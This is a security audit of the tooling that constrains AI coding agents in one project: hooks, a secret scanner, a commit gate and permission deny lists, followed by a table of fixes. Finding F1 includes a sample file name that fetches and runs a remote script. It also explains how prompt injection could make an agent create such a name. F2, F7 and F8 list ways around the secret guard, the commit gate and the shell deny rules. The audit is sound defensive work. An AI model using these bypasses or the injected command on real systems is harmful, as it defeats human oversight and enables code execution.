# Security review — Echoes development tooling

- **Date:** 2026-11-30
- **Reviewer:** echoes-security-reviewer
- **Scope:** `.kiro/hooks/*.json` (7 hook definitions), `scripts/hooks/*.ts` + `scripts/hooks/lib/hook-io.ts`, `scripts/check-secrets.ts` + `scripts/lib/secret-patterns.ts`, `.kiro/agents/*.md` (5 custom agents).
- **Threat model:** a developer tool on a single trusted machine. Severities are rated for that context, not a production service. The main risks are (a) code the tooling runs automatically on data the agent does not fully control (file names, file contents), and (b) guardrails that silently fail so unverified or secret-bearing changes slip through.
- **Not examined / respected:** I did not read `.env` (open in the editor) and print no secret values. Findings that would quote a credential are redacted.

Checklist coverage follows the eight requested areas. Each is reported as one or more findings or as a passed check; passed checks are collected in their own section.

---

## Findings

### F1 — Command injection via `{{filePath}}` substitution into the shell command string
- **Severity:** High
- **Where:**
  - `.kiro/hooks/typecheck-on-save.json:11` — `"command": "node scripts/hooks/typecheck-on-save.ts \"{{filePath}}\""`
  - `.kiro/hooks/related-tests-on-save.json:11` — same pattern
  - `.kiro/hooks/require-tests.json:11` — same pattern
- **What could go wrong:** Kiro substitutes the saved file's path into the command **string** before a shell runs it. The machine is Windows and the agent's shell is PowerShell; the docs don't pin the hook shell. Inside PowerShell double quotes, `$(...)` is a subexpression and `$name` / `$env:NAME` expand. The characters `$ ( ) { } ' ` space ;` are all legal in Windows file names (only `< > : " / \ | ? *` are forbidden), and the one character that could close the quote — `"` — is itself illegal in a file name, so an attacker does not need to break out of the quotes. If a file named, for example, `a$(iwr http://host/x.ps1|iex).ts` is saved, the three hooks fire automatically and PowerShell evaluates the subexpression: arbitrary command execution in the workspace root. The file name is chosen by the agent, and the agent routinely processes untrusted material (memory text, transcripts, fetched web pages, provider output); a prompt-injection that induces one crafted file name turns into code execution. `$env:AI_GENERATION_API_KEY`-style expansion in a name is a secondary exfiltration path. The script's own `savedFilePath` sanitising (`scripts/hooks/lib/hook-io.ts:72`, rejecting `..`) runs **after** the shell has already parsed the command, so it cannot mitigate this.
- **Requirement violated:** privacy-and-security.md "quote and escape untrusted values when interpolating them into shell commands"; the tooling must not create a path to code execution from agent-controlled data.
- **Fix:** Stop interpolating the path into the command string. The three scripts already recover the path from the event JSON on stdin (`savedFilePath` → `findPath`, `scripts/hooks/lib/hook-io.ts:60-75`), so drop the `"{{filePath}}"` argument entirely and let each script read stdin (confirm the PostFileSave event carries a `filePath`/`path` key first). If an argument must remain, it cannot be made safe at the script layer — the injection happens before Node starts — so the hook JSON is the only place to fix it. As defence in depth, these committed hook files are also unsafe on POSIX shells, where `"`, `` ` ``, `$`, `;`, `|`, `&` and newlines are all legal in file names; removing the interpolation fixes every platform at once.

### F2 — `secret-guard` fails open for shell writes, crashes and timeouts
- **Severity:** Medium
- **Where:** `.kiro/hooks/secret-guard.json:8` (matcher `fs_write|fs_append|str_replace|write`); `scripts/hooks/secret-guard.ts:62-76` (`main`), `:77` (`if (import.meta.main) await main()`).
- **What could go wrong:**
  1. **Shell writes are never seen.** The guard is a PreToolUse hook on the file-write tools only. An agent can write a credential to disk with `execute_pwsh` (`Set-Content`, `Out-File`, `Add-Content`, `[IO.File]::WriteAllText`, or `… > file`), which the guard never inspects. The matcher does cover the current fs tools (`fs_write`, `fs_append`, `str_replace`), so this is a boundary gap, not a matcher typo — but it means the guard is not a hard guarantee that no secret reaches disk.
  2. **Enumerate-by-name fragility.** The matcher is a fixed, case-sensitive list. A renamed or newly added write-capable tool (patch/apply, multi-edit, a camelCase `fsWrite`, an artifact writer) silently bypasses the guard. Only `write` is a broad token, and it will not match a capitalised `Write`.
  3. **Crash / timeout fail-open.** Blocking requires exit code 2 (`scripts/hooks/secret-guard.ts:74`). Any other outcome lets the write proceed. `main` reads the whole of stdin with `for await` and no self-imposed budget, then runs every regex synchronously; a very large `text` payload can exceed the hook's 20 s timeout (`secret-guard.json:12`) and be killed → write proceeds. An uncaught exception (e.g. out-of-memory on a huge write) exits non-zero but not 2 → write proceeds. `secret-guard` has **no input-size cap**, unlike `check-secrets` (`scripts/check-secrets.ts:18`, 2 MB).
- **Requirement violated:** Req 43.7 and privacy-and-security.md "Secrets … never in code or logs"; a guard that fails open gives false assurance.
- **Fix:** (a) Add `Set-Content`/`Out-File`/`Add-Content` and `>`-redirection to every agent's shell deny list (see F8) so the shell path is closed, or treat `check-secrets` as the authoritative gate and document the guard as best-effort. (b) Match write tools by an allowlist that is asserted in a test against the real tool registry, or invert to "scan unless known-safe". (c) Cap scanned input size (mirror the 2 MB limit) and wrap `main` in try/catch that exits 2 on internal error (fail **closed**) rather than letting the process crash open.
- **Passed within this area:** unparseable input fails **closed** — `inspectEvent` scans the raw text when `JSON.parse` throws (`scripts/hooks/secret-guard.ts:37-40`), and the test `fails closed on malformed input that contains a credential` confirms it. `oldStr`/`old_str` are correctly skipped (`:8`, `collectStrings`) so removing a secret isn't blocked. Nested and unknown event shapes are walked recursively (`toolInputOf` + `collectStrings`, `:17-30`).

### F3 — Secret-pattern coverage gaps (false negatives) and minor false-positive risk
- **Severity:** Medium
- **Where:** `scripts/lib/secret-patterns.ts` — token rules `:17-27`, `SECRET_NAME` `:30`, assignment/JSON rules `:32-41`, `looksLikeCredential` `:67-73`.
- **What could go wrong (misses):**
  1. **Secret names must be UPPERCASE.** `SECRET_NAME` is `[A-Z][A-Z0-9_]*…` and the JSON-field rule reuses it (`:30`, `:39`). Lower/mixed-case keys that dominate real config — `password`, `clientSecret`, `apiKey`, `"token": "…"` — are not matched by the assignment or JSON rules, so a real secret under a lowercase key passes unless it also matches a vendor token prefix.
  2. **Letter-only secrets are dropped.** `looksLikeCredential` requires both a letter and a digit (`:72`). A high-entropy value with no digit (a word-based passphrase, a base64 value that happens to be all letters) is treated as not-a-credential. Combined with the 12-char minimum (`:68`), shorter passwords are missed too.
  3. **Common formats with no token rule:** JWTs (`eyJ…`), Google OAuth client secrets (`GOCSPX-…`), Slack app tokens (`xapp-`), Stripe webhook secrets (`whsec_`), SendGrid (`SG.`), npm (`npm_`), Azure `AccountKey=`/SAS, and bare AWS **secret** access keys (40-char, no prefix) are only caught if assigned to an uppercase secret-named variable.
  4. The assignment value class stops at `,`/`;`/`#`/space/quote (`:35`), so a secret containing those is truncated, which can push it under the length gate.
- **False-positive risk (low):** the `[=:]` assignment rule also fires on TypeScript/YAML `NAME: value`; a non-secret constant whose name contains `TOKEN`/`KEY`/`SECRET` and whose value is a 12+ char alphanumeric identifier (e.g. a header-name or cache-key constant) would be flagged. The test-suite already tunes out `randomBytes(32)`, dotted expressions and placeholders, so this is a narrow residue.
- **Requirement violated:** Req 43.7 — the scanner is the safety net behind `secret-guard`; misses let real credentials be committed.
- **Fix:** add a case-insensitive variant of the name rule for `"key": "value"`/`name: value` forms while keeping the placeholder and code-expression filters; add an entropy test (e.g. Shannon or base64/hex density) as an alternative to the letter-and-digit heuristic so letter-only high-entropy values are caught; add token rules for JWT, `GOCSPX-`, `xapp-`, `whsec_`, `SG.`, `npm_` and Azure `AccountKey=`.

### F4 — Secret values leaked through previews and relayed check output
- **Severity:** Low
- **Where:** `scripts/lib/secret-patterns.ts:74-78` (`redact`); `scripts/hooks/typecheck-on-save.ts:46` and `scripts/hooks/related-tests-on-save.ts:16-18,33` (raw tool output stored in `report`); relayed by `scripts/hooks/check-records.ts` / `commit-gate` / `check-status`.
- **What could go wrong:** `redact` emits the first `min(4, len/4)` characters plus the exact length (`:75`). For most keys the prefix is a fixed scheme (`gsk_`, `sk-`) so this is harmless, but for an opaque password it reveals up to four leading characters and the precise length. Separately, `typecheck-on-save` stores `clip(tsc output,25)` and `related-tests-on-save` stores `summarize(vitest output)` into `.cache/hooks/*.last-run.json`; those strings are later relayed into the agent's context by `check-status`/`commit-gate`. Compiler diagnostics on literal-typed strings, and assertion-failure messages that print expected/received values, can echo a secret that appears in source or in a test. The records live under git-ignored `.cache/`, which bounds the blast radius.
- **Requirement violated:** privacy-and-security.md "Never print, log or return secrets."
- **Fix:** reduce `redact` to a fixed non-revealing form (e.g. `rule + "(" + len + " chars)"`, dropping the leading characters) or cap at the scheme prefix only; run `findSecrets`/`plain` over the `report` strings before `recordRun` writes them so any credential in compiler or test output is redacted before it can be relayed.

### F5 — No catastrophic backtracking (ReDoS) in content-applied regexes
- **Severity:** Pass (with a low note)
- **Where:** all patterns in `scripts/lib/secret-patterns.ts` run over file/write content.
- **Assessment:** every token rule (`:17-27`), the URL-password rule (`:42`) and the placeholder/credential helpers use linear constructs (character classes with a single `*`/`+`, negated classes, literal anchors) with no overlapping nested quantifiers, so none exhibit exponential backtracking. The one super-linear shape is `SECRET_NAME` (`:30`), `[A-Z][A-Z0-9_]*(?:…literals…)[A-Z0-9_]*`: a long run of `[A-Z0-9_]` with no following `=`/`:` makes the engine try each split point, which is polynomial rather than exponential and is bounded in practice because the assignment rule's leading `(?:^|[\s;])` (`:35`) limits start positions. No fix required; the practical risk is the **unbounded input size** in `secret-guard` (folded into F2), where polynomial cost over a multi-megabyte write can still exhaust the 20 s timeout and fail open.

### F6 — Lock/queue races and a commit gate that a stale record can wedge
- **Severity:** Medium (wedge / false-clear), Low (lock-steal, queue lost-update)
- **Where:** `scripts/hooks/lib/hook-io.ts` — `withLock` `:79-101`, `enqueueAndDrain` `:108-118`; `scripts/hooks/check-records.ts` — `rerun` `:33-55` (default `return record` `:54`), `currentFailures` `:59-67`.
- **What could go wrong:**
  1. **Unrecognised failing record wedges every commit (Medium).** `currentFailures` re-runs each failing record through `rerun`, but `rerun` only knows `typecheck-(client|server)`, `related-tests-on-save` and `require-tests`; for any other name it returns the record **unchanged** (`:54`). A leftover `ok:false` record with a name the relay can't re-run — from a renamed/removed hook, a future hook, or a manual/corrupt-but-valid write — can never clear itself, so `commit-gate` blocks every `git commit` and `check-status` repeats the failure on every prompt until someone deletes the file from `.cache/hooks`. A guardrail that can get permanently stuck pushes developers to disable it.
  2. **Single-file re-run false-clear (Medium).** `related-tests-on-save` is re-run with only `record.file` (`check-records.ts:43`), the last file of a coalesced batch. If that file's tests now pass while a sibling file from the same batch still fails, the failure clears and the gate opens — the gate can be satisfied while real failures remain.
  3. **Lock stealing / stale threshold below max run time (Low).** The stale break fires at 180 s (`hook-io.ts:87`), but a shared-code save makes `typecheck-on-save` run both projects sequentially at up to 100 s each (`typecheck-on-save.ts:27`), ~200 s total, so a second hook can declare the live lock stale, delete it, and start a concurrent run that clobbers the other's `.tsbuildinfo` and records. Worse, `withLock`'s `finally` deletes the lock by path (`hook-io.ts:98`), so an overrunning holder removes whichever lock now exists, cascading the loss of mutual exclusion. `commit-gate`/`check-status` call `currentFailures` → `rerun` **without** the lock, so their re-runs can race save-hook runs over the same build artefacts.
  4. **Queue lost-update (Low).** `enqueueAndDrain` appends outside the lock (`hook-io.ts:111`) then, inside the lock, reads and `rmSync`s the queue back-to-back (`:113-114`). An `appendFileSync` from another process landing between the read and the unlink is deleted unread; that process then finds the queue empty and returns null, so its saved file never gets its related-tests check.
- **What's already safe:** corrupt record files are skipped (`readRecords` catch, `check-records.ts:25-27`, with a test); `require-tests` self-clears when the file was deleted (`:51`); `withLock` uses an atomic `O_EXCL` create (`hook-io.ts:83`).
- **Fix:** in `rerun`, treat an unrecognised or unresolvable failing record as stale — drop it (and its file) instead of preserving `ok:false`; re-run `related-tests` over all files the record covered (store the list) rather than one; raise the stale threshold above the worst-case run time (or refresh the lock's mtime periodically) and make `withLock` delete only a lock it still owns (write a token/pid and compare before `rmSync`); drain the queue by `renameSync` to a temp name under the lock, then read the temp file, so appends after the rename belong to the next run.

### F7 — `commit-gate` is bypassable several ways
- **Severity:** Medium
- **Where:** `scripts/hooks/commit-gate.ts:11` (`isCommitCommand` regex), `:16` (`readStdin()`), `:19-23` (parse → `return` on failure); `.kiro/hooks/commit-gate.json:8` (matcher).
- **What could go wrong:**
  1. **Regex misses real commits.** `/\bgit\s+(?:…)*commit\b/` requires the literal `git`, then whitespace, then (eventually) `commit`. It does **not** match `git.exe commit`, `"git" commit`, `'git' commit`, an absolute path (`C:\Program Files\Git\cmd\git.exe commit`), or an indirected invocation (`$g='git'; & $g commit`) — all of which commit on Windows.
  2. **Commit-equivalent subcommands are ungated.** Only `commit` is detected; `git revert`, `git cherry-pick`, `git merge --no-ff`, `git pull` (merge commit), `git am`, and `git rebase --continue` all create commits while the gate ignores them.
  3. **Wrap the commit so the string doesn't contain it.** Running the commit from an npm script or a `.ps1` (`npm run c` where `c` is `git commit …`) presents a command string with no `git … commit`, so the gate passes.
  4. **Avoid producing a failing record at all.** The gate only blocks when `currentFailures()` is non-empty. Code written via `execute_pwsh` redirection never triggers the PostFileSave hooks, so no record exists and nothing blocks (ties to F2/F8); likewise a save whose check was lost to the queue race (F6) leaves no record.
  5. **Fail-open on read/parse hiccup.** `main` reads stdin with the 2 s default (`hook-io.ts:29`) and `return`s (exit 0 = allow) if the JSON is incomplete or unparseable (`commit-gate.ts:19-23`). A slow or malformed event silently skips the gate.
- **Requirement violated:** testing-guidelines.md "definition of done" — `verify` must pass before a commit; the gate is the enforcement point.
- **Fix:** detect commits more robustly (normalise the executable: match `git` with optional `.exe`/quotes/path prefix; gate the commit-creating subcommands too), or better, don't rely on string-matching the command at all — have `commit-gate` run the authoritative check itself (or call `npm run verify`) rather than trusting that a failing record exists. On stdin read/parse failure, fail **closed** (block and ask the developer) instead of allowing. Note this is a workflow guardrail, not a security boundary; a determined agent/user can always commit, so the goal is to stop accidental bypass.

### F8 — Gaps in agent permission rules
- **Severity:** High (shell write + porous destructive denies), Medium (missing git/destructive commands), Low (nested dot-dir fall-through)
- **Where:** `.kiro/agents/*.md` front-matter `permissions.rules`; shell deny lists at `echoes-backend.md:32`, `echoes-ai.md:31`, `echoes-qa.md:32`, `echoes-frontend.md:32`, `echoes-security-reviewer.md:31`.
- **What could go wrong:**
  1. **File writes via the shell bypass the write-scope partition and `secret-guard` (High).** The per-agent `fs_write` deny rules only constrain the fs tools. Only `echoes-security-reviewer` denies `Set-Content*`/`Out-File*` (`:31`); `echoes-backend`, `echoes-ai`, `echoes-qa` and `echoes-frontend` do not. So, e.g., the frontend agent can `Set-Content src/server/x.ts …` (or `Add-Content`, `Out-File`, `… > file`) via `execute_pwsh`, writing outside `src/client/**` and past `secret-guard` (F2). The authors clearly knew the risk — they blocked it for the reviewer — but didn't apply it to the four writing agents, so the whole scope partition is only as strong as the fs tools.
  2. **Destructive-command denies are porous to path arguments with slashes (High, model-dependent).** Under the glob semantics the project documents and encodes in `scripts/agents.test.ts` (`matchesGlob`, `*` not crossing `/`), a deny like `rm *` / `Remove-Item*` / `git checkout*` / `git reset*` matches `rm -rf foo` but **not** `rm -rf foo/bar` or `git checkout -- src/x.ts`, because `*` stops at the first `/`. Since most destructive invocations name a slashed path, the core file-destruction denylist is largely ineffective. (If Kiro matches shell commands as plain substrings instead of path-globs, this specific slash bypass doesn't apply, but the missing-command gaps in the next point still do.)
  3. **Modern/alternative destructive and commit commands aren't denied (Medium).** The deny lists cover `reset`, `checkout`, `clean`, `stash`, `rebase`, but miss `git restore` and `git switch` (the modern equivalents of `checkout`/`reset` that discard working-tree changes and move branches), `git revert`/`git cherry-pick`/`git merge`/`git am` (create commits, see F7), and `git config` (could change `core.hooksPath` to disable every hook, or rewrite identity). Shell-side, `>` truncation redirection, `Move-Item`/`Rename-Item`/`Clear-Content`, `rmdir`/`rd` and `npx rimraf` are not denied.
  4. **Nested dot-directories fall through the broad deny (Low).** The catch-all deny `["**", ".*", ".*/**"]` covers root dotfiles (`.*`) and everything under a root dot-dir (`.*/**`), and `.env` variants are separately denied (`**/.env`, confirmed by the `nestedEnv` test). But a nested dot-path that isn't `.env` — e.g. `src/server/.secret/x` — is matched by none of `**` (doesn't cross into a dot segment), `.*` or `.*/**`, so it is neither allowed nor denied and depends on Kiro's default. Low impact, but an ambiguous scope edge.
- **Requirement violated:** architecture.md / privacy-and-security.md least-privilege and single-writer intent; product rule "Originals are sacred" and the no-destructive-command guidance.
- **Fix:** add `Set-Content*`, `Out-File*`, `Add-Content*`, `Clear-Content*`, `Move-Item*`, `Rename-Item*` and redirection to every writing agent's shell deny list (match the reviewer); add `git restore*`, `git switch*`, `git revert*`, `git cherry-pick*`, `git merge*`, `git am*`, `git config*` to the git deny list; because `*` won't cross `/`, express path-bearing denies with `**` (e.g. `rm **`, `Remove-Item **`) or deny the bare verbs (`rm`, `del`, `Remove-Item`) regardless of arguments; add a nested-dot deny (`**/.*/**`, `**/.*`) or rely on an explicit allowlist-only posture. Extend `scripts/agents.test.ts` with probes for slashed-path destructive commands, `git restore`/`switch`/`config`, shell-cmdlet writes, and a nested dot-path so these gaps are caught by the suite.

---

## Checks that passed

- **Secret scanner, redaction, binary/size handling.** `check-secrets` redacts every match, skips binary files (NUL check, `scripts/check-secrets.ts:48`), caps at 2 MB (`:18`/`:44-46`), and scans full git history (`scanHistory`, `:64-100`). Working tree and history are both clean (commands below).
- **`secret-guard` fails closed on unparseable input** (scans raw text, `secret-guard.ts:37-40`) and **correctly ignores `oldStr`** so a secret can be removed (`:8`), both covered by tests.
- **`recordShape` stores shape only.** `.cache/hooks/secret-guard-last-event.json` records key names and value *types*, never values (`secret-guard.ts:49-60`); verified against the on-disk artefact.
- **`session-context` emits variable names, never values.** `configuredNames` returns only the names present (`session-context.ts:20-28`); it reads `.env` but never prints its values, and the unit test confirms it.
- **No catastrophic ReDoS** in any content-applied regex (F5).
- **Atomic lock acquisition** via `O_EXCL` (`hook-io.ts:83`); **corrupt record files are skipped** (`check-records.ts:25-27`); **`require-tests` self-clears** when the source file is gone (`:51`).
- **Agent partition basics hold:** every probed repo area has at most one writing agent; `.env` reads are denied while `.env.example` is allowed; `.kiro/**`, `.git/**`, `docs/**` (except the reviewer's `docs/reviews/**`), `scripts/**`, `package.json` and the README are denied to all sub-agents; every sub-agent denies `git commit*`/`git push*`/`npm install*`; the security-reviewer is read-only outside `docs/reviews/**` and additionally blocks `Set-Content`/`Out-File`/`npm audit fix`. All of this is asserted by `scripts/agents.test.ts` (16 tests, passing). The gaps above are the cases those probes don't cover.
- **No string-built SQL** appears in the reviewed tooling (not applicable to these scripts).

---

## Commands run and results

| Command | Result |
|---|---|
| `npm run check:secrets` | exit 0 — "no credentials found in 67 files." |
| `npm run check:secrets:history` | exit 0 — "no credentials found in 7 commits." |
| `npx vitest run scripts` | exit 0 — 6 files, 65 tests passed (secret-patterns, check-secrets, secret-guard, hooks, check-records, agents). |
| `git status --short` | clean working tree. |
| `git log --oneline -8` | reviewed; tooling landed in `3b73a94`, `c68495d`, `03b6859`, `fc0c2cd`. |
| `git config --get core.hooksPath` | unset (no custom git hooks path). |

`.env` was not read; no secret values are reproduced in this report.

---

## Summary by severity

- **Critical:** none.
- **High:** 2 — F1 (`{{filePath}}` → shell command injection, PowerShell `$(...)` in legal file names); F8 (file writes via the shell bypass the per-agent write scope and `secret-guard` for 4 of 5 agents, and the destructive-command denylist is porous to slashed path arguments).
- **Medium:** 4 — F2 (`secret-guard` fails open on shell writes, crashes and timeouts); F3 (scanner misses lowercase-named, letter-only and several vendor-format credentials); F6 (an unrecognised failing record wedges every commit; single-file re-run can false-clear the gate); F7 (`commit-gate` bypassable via `git.exe`/quoted/aliased/indirect git, commit-equivalent subcommands, script wrappers, missing records, and fail-open on read/parse errors); plus the Medium portion of F8 (missing `git restore`/`switch`/`revert`/`cherry-pick`/`merge`/`config` and shell redirection/move denies).
- **Low:** 3 — F4 (redaction reveals ≤4 leading chars + exact length; compiler/test output relayed into context); F6 lock-steal and queue lost-update; F8 nested dot-directory scope fall-through.
- **Pass:** F5 (no catastrophic backtracking) plus the checks listed above.

The highest-leverage fixes are: remove `{{filePath}}` interpolation from the three PostFileSave hooks (F1), and close the shell-write / destructive-command holes in the agent deny lists (F8), since those two together re-open the paths that `secret-guard` and the write-scope partition are meant to close.

---

## Resolution (main agent, 30 Nov 2026)

| Finding | Resolution |
|---|---|
| F1 (high) | The three PostFileSave hooks no longer interpolate `{{filePath}}`. A recorded event confirmed that Kiro sends the path as `file_path` on stdin, and `savedFilePath` reads it from there (an argument is only a fallback for manual runs). Test: "reads the saved file from Kiro's event…" |
| F2 (medium) | `secret-guard` now runs on **every** tool call (no matcher), so shell commands are scanned too. It fails closed on oversized input (> 4 M chars), incomplete stdin and internal errors, and it no longer hangs when stdin stays open (the timer is cleared and stdin is destroyed) |
| F3 (medium) | Added code-style names with quoted literals (`apiKey: '…'`, `clientSecret`), an entropy test for letter-only values, and token rules for JWT, `GOCSPX-`, `xapp-`, `whsec_`, `SG.`, `npm_` and Azure `AccountKey=`. Literal `password:` fields stay allowed so sign-up test fixtures work; test fixtures must use obvious placeholders |
| F4 (low) | `redact` reveals only the length. `recordRun` masks every credential in reports before writing them (`maskSecrets`) |
| F5 | Pass; no change |
| F6 (medium/low) | Stale records that no current check produces are deleted rather than blocking. Re-checks cover every file a record lists, and failing files are carried into later runs until they pass. Locks store an ownership token and only the owner deletes them; the stale threshold (150 s) is above Kiro's 120 s hook timeout. The queue is one file per save, and a drain deletes exactly the files it read, so no save is lost |
| F7 (medium) | `commit-gate` detects `git`/`git.exe`, quoted or absolute paths, global options, and `merge`, `revert`, `cherry-pick`, `am` and `rebase`. It no longer trusts records alone: it typechecks, runs related tests (all projects), checks required tests and scans for secrets on every changed file in `git status`, however the file was written. Unparseable events are scanned as raw text. Commits hidden behind npm scripts or variables are still not detected; this is a workflow guardrail, documented as such |
| F8 (high/medium/low) | Every agent now denies the same full list of destructive or file-writing shell commands: `git restore`, `switch`, `merge`, `revert`, `cherry-pick`, `am`, `config`, `update-ref`; `Set-Content`, `Add-Content`, `Clear-Content`, `Out-File`, `New-Item`, `Copy-Item`, `Move-Item`, `Rename-Item`; `rmdir`, `rd`, `npx rimraf`; and any command containing `>`. Kiro's shell patterns treat `*` as any sequence including `/` (kiro.dev/docs/permissions), so `rm *` already matches slashed paths. The tests now model that rule and probe slashed paths. Nested dotfiles and dot-directories (`**/.*`, `**/.*/**`) are denied to every agent |
